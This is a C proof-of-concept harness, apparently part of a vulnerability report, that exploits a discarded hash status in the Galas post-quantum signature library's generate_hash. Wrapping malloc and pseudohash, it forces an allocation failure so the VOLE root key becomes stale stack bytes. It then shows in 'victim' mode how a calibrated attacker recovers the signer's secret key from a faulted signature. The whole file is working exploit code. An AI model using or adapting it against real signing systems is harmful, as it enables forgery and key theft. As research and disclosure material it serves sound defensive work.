/* sign-12-10: generate_hash (galas/xof.c:51-73) discards the pseudohash status (:64). When an
 * allocation inside the contest pseudohash fails (auxfunc.c), the local block[128] (:63) is never
 * written and its stale stack bytes become the XOF output (:68). In sig_sign the first H3 squeeze is
 * the VOLE root key (SIG_AlgorithmInstance.c:297, random_oracle.c:58-64); the second squeeze
 * (iv_pre) recomputes block 0 and is correct, and the verifier never recomputes the root key, so
 * sig_sign returns 0 with a valid signature whose root key is stack residue.
 *
 * Linked with the unmodified Galas sources and
 *   -Wl,--wrap=malloc,--wrap=pseudohash,--wrap=galas_H3_final,--wrap=galas_vole_commit
 * While armed, the first pseudohash call inside galas_H3_final fails its first allocation.
 * The galas_vole_commit wrapper records the root key that the signer used.
 *
 * Usage: prog probe       fresh random key; one faulted signature. Prints rc, verify, the root key
 *                         and each 8-byte word classified against /proc/self/maps.
 *        prog victim HEX  fresh random key (in a new process, so with a new address layout); one
 *                         faulted and one unfaulted signature. The attacker takes HEX, the root key
 *                         a calibration process of the same build printed, runs VOLE.Commit with
 *                         iv = H4(iv_pre) from each signature, compares the corrections with the
 *                         published c, and reads k = d xor u. The secret key is used only to report
 *                         the comparison. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include "instances.h"
#include "vole.h"
#include "bavc.h"
#include "random_oracle.h"
#include "universal_hashing.h"
#include "SIG_AlgorithmInstance.h"

void galas_set_kat_seed(const uint8_t *seed, unsigned long long len);
void *__real_malloc(size_t);
int __real_pseudohash(int, const unsigned char *, unsigned long long, unsigned char *);
void __real_galas_H3_final(galas_H3_ctx *, uint8_t *, size_t, uint8_t *);
void __real_galas_vole_commit(const uint8_t *, const uint8_t *, unsigned, const galas_paramset_t *,
                              galas_bavc_t *, uint8_t *, uint8_t *, uint8_t **);

static int armed, in_h3, h3_calls, fail_next, fired;
static uint8_t used_root[64];
static unsigned used_len;

void *__wrap_malloc(size_t n)
{
    if (fail_next) { fail_next = 0; fired++; return NULL; }
    return __real_malloc(n);
}
int __wrap_pseudohash(int bits, const unsigned char *m, unsigned long long ml, unsigned char *out)
{
    int r;
    if (in_h3 && h3_calls++ == 0) fail_next = 1;
    r = __real_pseudohash(bits, m, ml, out);
    fail_next = 0;
    return r;
}
void __wrap_galas_H3_final(galas_H3_ctx *ctx, uint8_t *digest, size_t dlen, uint8_t *iv)
{
    in_h3 = armed; h3_calls = 0;
    __real_galas_H3_final(ctx, digest, dlen, iv);
    in_h3 = 0;
}
void __wrap_galas_vole_commit(const uint8_t *rk, const uint8_t *iv, unsigned ellhat, const galas_paramset_t *ps,
                              galas_bavc_t *vc, uint8_t *c, uint8_t *u, uint8_t **v)
{
    used_len = ps->p.lambda / 8;
    memcpy(used_root, rk, used_len);
    __real_galas_vole_commit(rk, iv, ellhat, ps, vc, c, u, v);
}

static void rnd(uint8_t *b, size_t n)
{
    FILE *f = fopen("/dev/urandom", "rb");
    if (!f || fread(b, 1, n, f) != n) exit(7);
    fclose(f);
}

static const char *classify(uint64_t v, uint64_t *off)
{
    static char name[300];
    char line[512];
    FILE *f = fopen("/proc/self/maps", "r");
    *off = 0;
    snprintf(name, sizeof name, "-");
    while (f && fgets(line, sizeof line, f)) {
        unsigned long lo, hi; char path[256] = "";
        if (sscanf(line, "%lx-%lx %*s %*s %*s %*s %255[^\n]", &lo, &hi, path) >= 2 && v >= lo && v < hi) {
            const char *b = strrchr(path, '/');
            snprintf(name, sizeof name, "%s", path[0] ? (b ? b + 1 : path) : "anon");
            *off = v - lo;
            break;
        }
    }
    if (f) fclose(f);
    return name;
}

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "probe";
    const galas_paramset_t *ps = galas_get_paramset(GALAS_INSTANCE);
    unsigned lambda = ps->p.lambda, lb = lambda / 8;
    unsigned ellhat = 5 * lambda / 2 + 3 * lambda + GALAS_UNIVERSAL_HASH_B_BITS, eb = (ellhat + 7) / 8;
    size_t clen = (size_t)(ps->p.tau - 1) * eb, off_d = clen + lb + GALAS_UNIVERSAL_HASH_B;
    unsigned long long PKL = sig_get_pk_len_bytes(), SKL = sig_get_sk_len_bytes(), SNL = sig_get_sn_len_bytes();
    size_t off_ivpre = SNL - 4 - GALAS_IV_SIZE;
    uint8_t seed[48], faulted_root[64], pk[128], sk[128], *m = __real_malloc(33), *sn[2];
    unsigned long long a = PKL, b = SKL, sl;
    int rc[2], vr[2], fr[2], runs = strcmp(mode, "probe") ? 2 : 1;

    rnd(seed, sizeof seed); galas_set_kat_seed(seed, sizeof seed);
    if (sig_keygen(pk, &a, sk, &b)) return 3;
    rnd(m, 33);
    for (int i = 0; i < runs; i++) {                     /* 0: faulted, 1: unfaulted control */
        sn[i] = calloc(1, SNL); sl = SNL;
        armed = i == 0; fired = 0;
        rc[i] = sig_sign(sk, SKL, m, 33, sn[i], &sl);
        armed = 0; fr[i] = fired;
        vr[i] = rc[i] == 0 ? sig_verify(pk, PKL, sn[i], sl, m, 33) : -99;
        if (i == 0) memcpy(faulted_root, used_root, used_len);
    }

    if (!strcmp(mode, "probe")) {
        printf("%s rc=%d verify=%d faults=%d root=", GALAS_INSTANCE_NAME, rc[0], vr[0], fr[0]);
        for (unsigned i = 0; i < used_len; i++) printf("%02x", faulted_root[i]);
        printf(" words=");
        for (unsigned i = 0; i < used_len; i += 8) {
            unsigned n = used_len - i < 8 ? used_len - i : 8;
            uint64_t v = 0, off;
            memcpy(&v, faulted_root + i, n);
            const char *nm = classify(v, &off);
            printf("%s%llx:%s", i ? "," : "", (unsigned long long)v, nm);
            if (strcmp(nm, "-")) printf("+0x%llx", (unsigned long long)off);
        }
        printf("\n");
        return rc[0] != 0 || vr[0] != 0 || fr[0] != 1;
    }

    /* victim: the attacker uses the calibration root key */
    uint8_t tmpl[64] = {0}, *c2 = calloc(1, clen + 1), *u = calloc(1, eb), *vb = calloc(lambda, eb), **v = calloc(lambda, sizeof *v);
    const char *hex = argc > 2 ? argv[2] : "";
    if (strlen(hex) != 2 * lb) { printf("template must have %u hex digits\n", 2 * lb); return 2; }
    for (unsigned i = 0; i < lb; i++) sscanf(hex + 2 * i, "%2hhx", &tmpl[i]);
    for (unsigned i = 0; i < lambda; i++) v[i] = vb + (size_t)i * eb;
    int match[2], krec[2];
    for (int i = 0; i < 2; i++) {
        uint8_t iv[GALAS_IV_SIZE], kk[64];
        galas_H4_ctx h4; galas_bavc_t vc;
        galas_H4_init(&h4, lambda); galas_H4_update(&h4, sn[i] + off_ivpre); galas_H4_final(&h4, iv);
        __real_galas_vole_commit(tmpl, iv, ellhat, ps, &vc, c2, u, v);
        match[i] = !memcmp(c2, sn[i], clen);
        for (unsigned j = 0; j < lb; j++) kk[j] = sn[i][off_d + j] ^ u[j];
        krec[i] = !memcmp(kk, sk + lb, lb);
        galas_bavc_clear(&vc);
    }
    printf("%s faulted: rc=%d verify=%d faults=%d root key equals the calibration value: %s; VOLE.Commit(template) gives c: %s; k = d xor u: %s\n",
           GALAS_INSTANCE_NAME, rc[0], vr[0], fr[0], memcmp(faulted_root, tmpl, lb) ? "no" : "yes",
           match[0] ? "yes" : "no", krec[0] ? "SECRET KEY RECOVERED" : "no");
    printf("%s control: rc=%d verify=%d faults=%d; template gives c: %s; k recovered: %s\n",
           GALAS_INSTANCE_NAME, rc[1], vr[1], fr[1], match[1] ? "yes" : "no", krec[1] ? "yes" : "no");
    int ok = rc[0] == 0 && vr[0] == 0 && fr[0] == 1 && match[0] && krec[0] && rc[1] == 0 && vr[1] == 0 && fr[1] == 0 && !match[1] && !krec[1];
    printf("RESULT=%s\n", ok ? "OK" : "MISMATCH");
    return ok ? 0 : 1;
}
